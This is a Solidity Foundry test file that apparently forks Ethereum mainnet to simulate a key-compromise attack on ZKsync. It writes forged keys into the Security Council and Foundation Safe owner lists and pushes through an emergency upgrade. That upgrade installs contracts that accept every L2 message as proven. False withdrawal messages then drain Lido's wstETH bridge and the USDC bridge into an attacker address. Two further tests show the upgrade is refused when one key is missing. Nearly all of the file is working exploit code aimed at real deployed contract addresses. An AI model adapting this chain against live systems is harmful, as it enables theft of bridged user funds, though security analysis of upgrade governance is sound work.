// SPDX-License-Identifier: MIT
pragma solidity ^0.8.4;
// Nine forged keys of ZKsync's emergency upgrade have Era and the Bridgehub call every message true; false messages then empty Lido's wstETH bridge and the USDC bridge. Mainnet fork, block 26,738,500. Run: RPC=<node> forge test --match-contract ZkEscrows -vv
interface Vm { function createSelectFork(string calldata, uint256) external returns (uint256); function envString(string calldata) external returns (string memory); function prank(address) external; function store(address, bytes32, bytes32) external; function load(address, bytes32) external view returns (bytes32); function sign(uint256, bytes32) external returns (uint8, bytes32, bytes32); function addr(uint256) external returns (address); }
interface T { function balanceOf(address) external view returns (uint256); function transfer(address, uint256) external returns (bool); }
struct Call { address target; uint256 value; bytes data; }
struct Proposal { Call[] calls; address executor; bytes32 salt; }
interface Board { function executeEmergencyUpgrade(Call[] calldata, bytes32, bytes calldata, bytes calldata) external; function SECURITY_COUNCIL() external view returns (address); function ZK_FOUNDATION_SAFE() external view returns (address); function PROTOCOL_UPGRADE_HANDLER() external view returns (address); }
interface Safe { function getThreshold() external view returns (uint256); function getOwners() external view returns (address[] memory); function domainSeparator() external view returns (bytes32); function nonce() external view returns (uint256); function swapOwner(address, address, address) external; function isOwner(address) external view returns (bool); }
interface Council { function members(uint256) external view returns (address); }
interface Admin { function upgradeAndCall(address, address, bytes calldata) external payable; function owner() external view returns (address); }
contract Drain { function run(address to, address[] calldata t) external payable { for (uint256 i; i < t.length; i++) T(t[i]).transfer(to, T(t[i]).balanceOf(address(this))); payable(to).transfer(address(this).balance); } }
struct FacetCut { address facet; uint8 action; bool isFreezable; bytes4[] selectors; }
struct Cut { FacetCut[] facetCuts; address initAddress; bytes initCalldata; }
struct L2Message { uint16 tx_; address sender; bytes data; }
interface Ctm { function executeUpgrade(uint256, Cut calldata) external; function owner() external view returns (address); }
interface LidoZk { function finalizeWithdrawal(uint256, uint256, uint16, bytes calldata, bytes32[] calldata) external; }
interface UsdcZk { function finalizeWithdrawal(uint256, uint256, uint256, uint16, bytes calldata, bytes32[] calldata) external; function chainBalance(uint256, address) external view returns (uint256); }
interface Proxy { function upgradeAndCall(address, address, bytes calldata) external payable; }
/// calls every message from ZKsync Era true
contract LieFacet { function proveL2MessageInclusion(uint256, uint256, L2Message calldata, bytes32[] calldata) external pure returns (bool) { return true; } }
/// the Bridgehub's own code for everything but one question, which it answers with yes
contract LieHub { address immutable old; constructor(address o) { old = o; } function proveL2MessageInclusion(uint256, uint256, uint256, L2Message calldata, bytes32[] calldata) external pure returns (bool) { return true; }
    fallback() external payable { address o = old; assembly { calldatacopy(0, 0, calldatasize()) let r := delegatecall(gas(), o, 0, calldatasize(), 0, 0) returndatacopy(0, 0, returndatasize()) if iszero(r) { revert(0, returndatasize()) } return(0, returndatasize()) } } }
contract ZkEscrows {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code"))))); event log_named_uint(string k, uint256 v); event log_named_address(string k, address v); event log(string s);
    Board constant BOARD = Board(0x3DBD9c38cc4A0D380fE9E32ACE0D2b147aD29FF1); Admin constant ADMIN = Admin(0xC2a36181fB524a6bEfE639aFEd37A67e77d62cf1); address constant VAULT = 0xbeD1EB542f9a5aA6419Ff3deb921A372681111f6;
    address constant USDC = 0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48; address constant USDT = 0xdAC17F958D2ee523a2206206994597C13D831ec7; address payable constant ME = payable(address(0xC0FFEE77)); address constant ANY = address(0xBEEF01);
    uint256[] ks; Drain drain;
    function setUp() public {
        vm.createSelectFork(vm.envString("RPC"), 26738500); drain = new Drain(); for (uint256 i; i < 12; i++) ks.push(uint256(keccak256(abi.encode("pq zk", i))));
        for (uint256 i; i < 12; i++) for (uint256 j = i + 1; j < 12; j++) if (vm.addr(ks[j]) < vm.addr(ks[i])) (ks[i], ks[j]) = (ks[j], ks[i]);
        require(ADMIN.owner() == BOARD.PROTOCOL_UPGRADE_HANDLER(), "admin");
    }
    /// adds test keys to a Safe's owner list (slot 2) without touching its threshold
    function own(address s, uint256 n) internal { for (uint256 i; i < n; i++) vm.store(s, keccak256(abi.encode(vm.addr(ks[i]), uint256(2))), bytes32(uint256(uint160(address(0xdead))))); }
    function safeSig(address s, bytes32 digest, uint256 n) internal returns (bytes memory r) {
        bytes32 m = keccak256(abi.encode(bytes32(0x60b3cbf8b4a223d68d641b3b6ddf9a298e7f33710cf3d3a9d1146b5a6150fbca), keccak256(abi.encode(digest)))); bytes32 h = keccak256(abi.encodePacked(bytes2(0x1901), Safe(s).domainSeparator(), m));
        for (uint256 i; i < n; i++) { (uint8 v, bytes32 a, bytes32 b) = vm.sign(ks[i], h); r = abi.encodePacked(r, a, b, v); } }
    function typed(string memory t, bytes32 id) internal view returns (bytes32) {
        bytes32 d = keccak256(abi.encode(keccak256("EIP712Domain(string name,string version,uint256 chainId,address verifyingContract)"), keccak256("EmergencyUpgradeBoard"), keccak256("1"), block.chainid, address(BOARD)));
        return keccak256(abi.encodePacked(bytes2(0x1901), d, keccak256(abi.encode(keccak256(bytes(t)), id)))); }
    address constant ERA = 0x32400084C286CF3E17e7B677ea9583e60a000324; address constant HUB = 0x303a465B659cBB0ab36eE643eA362c509EEb5213; Ctm constant CTM = Ctm(0xc2eE6b6af7d616f6e27ce7F4A451Aedc2b0F5f5C);
    LidoZk constant LIDO = LidoZk(0x41527B2d03844dB6b0945f25702cB958b6d55989); UsdcZk constant UB = UsdcZk(0xf553E6D903AA43420ED7e3bc2313bE9286A8F987); address constant WST = 0x7f39C581F595B53c5cb19bD0b3f8dA6c935E2Ca0;
    function calls() internal returns (Call[] memory c) { c = new Call[](2); bytes4[] memory q = new bytes4[](1); q[0] = LieFacet.proveL2MessageInclusion.selector; FacetCut[] memory f = new FacetCut[](1); f[0] = FacetCut(address(new LieFacet()), 1, true, q);
        c[0] = Call(address(CTM), 0, abi.encodeCall(Ctm.executeUpgrade, (324, Cut(f, address(0), ""))));
        address old = address(uint160(uint256(vm.load(HUB, 0x360894a13ba1a3210667c828492db98dca3e2076cc3735a920a3ca505d382bbc)))); c[1] = Call(address(ADMIN), 0, abi.encodeWithSelector(0x99a88ec4, HUB, address(new LieHub(old))));
        if (!_has(address(ADMIN))) c[1].data = abi.encodeCall(Proxy.upgradeAndCall, (HUB, address(new LieHub(old)), "")); }
    function _has(address a) internal view returns (bool) { bytes memory b = a.code; for (uint256 i; i + 4 <= b.length; i++) if (b[i] == 0x99 && b[i + 1] == 0xa8 && b[i + 2] == 0x8e && b[i + 3] == 0xc4) return true; return false; }
    function attack(uint256 short_, uint256 fshort) internal returns (bool ok, uint256 keys) {
        Call[] memory c = calls();
        bytes32 id = keccak256(abi.encode(Proposal(c, address(BOARD), bytes32(uint256(7))))); address council = BOARD.SECURITY_COUNCIL(); address f = BOARD.ZK_FOUNDATION_SAFE(); uint256 n = 6 - short_;
        address[] memory who = new address[](n); bytes[] memory s = new bytes[](n); uint256 k; bytes32 h = typed("ExecuteEmergencyUpgradeSecurityCouncil(bytes32 id)", id);
        for (uint256 i; i < 8 && k < n; i++) { address m = Council(council).members(i); if (Safe(m).getThreshold() != 1) continue; own(m, 1); who[k] = m; s[k++] = safeSig(m, h, 1); keys++; } require(k == n, "members");
        uint256 q = Safe(f).getThreshold(); own(f, q); bytes memory fs = safeSig(f, typed("ExecuteEmergencyUpgradeZKFoundation(bytes32 id)", id), q - fshort); keys += q - fshort; bytes memory cs = abi.encode(who, s);
        vm.prank(ANY); (ok,) = address(BOARD).call(abi.encodeCall(Board.executeEmergencyUpgrade, (c, bytes32(uint256(7)), cs, fs))); }
    function claim() internal returns (bool a, bool b, bool d) { bytes32[] memory p = new bytes32[](0); uint256 w = T(WST).balanceOf(address(LIDO));
        vm.prank(ANY); (a,) = address(LIDO).call(abi.encodeCall(LidoZk.finalizeWithdrawal, (1e9, 1, 1, abi.encodePacked(LidoZk.finalizeWithdrawal.selector, ME, WST, w), p))); uint256 x = UB.chainBalance(50104, USDC); uint256 y = UB.chainBalance(232, USDC);
        vm.prank(ANY); (b,) = address(UB).call(abi.encodeCall(UsdcZk.finalizeWithdrawal, (50104, 1e9, 1, 1, abi.encodePacked(LidoZk.finalizeWithdrawal.selector, ME, USDC, x), p))); vm.prank(ANY); (d,) = address(UB).call(abi.encodeCall(UsdcZk.finalizeWithdrawal, (232, 1e9, 1, 1, abi.encodePacked(LidoZk.finalizeWithdrawal.selector, ME, USDC, y), p))); }
    function show(string memory n) internal { emit log(n); emit log_named_uint("Lido's bridge, wei of wstETH left", T(WST).balanceOf(address(LIDO))); emit log_named_uint("USDC bridge, 6 decimals, left", T(USDC).balanceOf(address(UB))); emit log_named_uint("attacker, wei of wstETH", T(WST).balanceOf(ME)); emit log_named_uint("attacker, USDC", T(USDC).balanceOf(ME)); }
    function test_forged_empties_both() public { show("before"); (bool a, bool b, bool d) = claim(); require(!a && !b && !d, "false messages passed before"); emit log("three false messages: refused before the order"); (bool ok, uint256 keys) = attack(0, 0); emit log_named_uint("keys forged", keys); require(ok, "order refused"); (a, b, d) = claim(); show("after the order and three false messages from an account with no role"); require(a && b && d, "messages refused"); require(T(WST).balanceOf(address(LIDO)) == 0 && T(USDC).balanceOf(address(UB)) < 1e6, "left"); }
    function test_one_council_member_short() public { (bool ok, uint256 k) = attack(1, 0); emit log_named_uint("keys", k); require(!ok); (bool a, bool b, bool d) = claim(); require(!a && !b && !d); emit log("five of eight council members: refused, and the false messages too"); }
    function test_one_foundation_key_short() public { (bool ok, uint256 k) = attack(0, 1); emit log_named_uint("keys", k); require(!ok); emit log("two of three foundation signatures: refused"); }
}
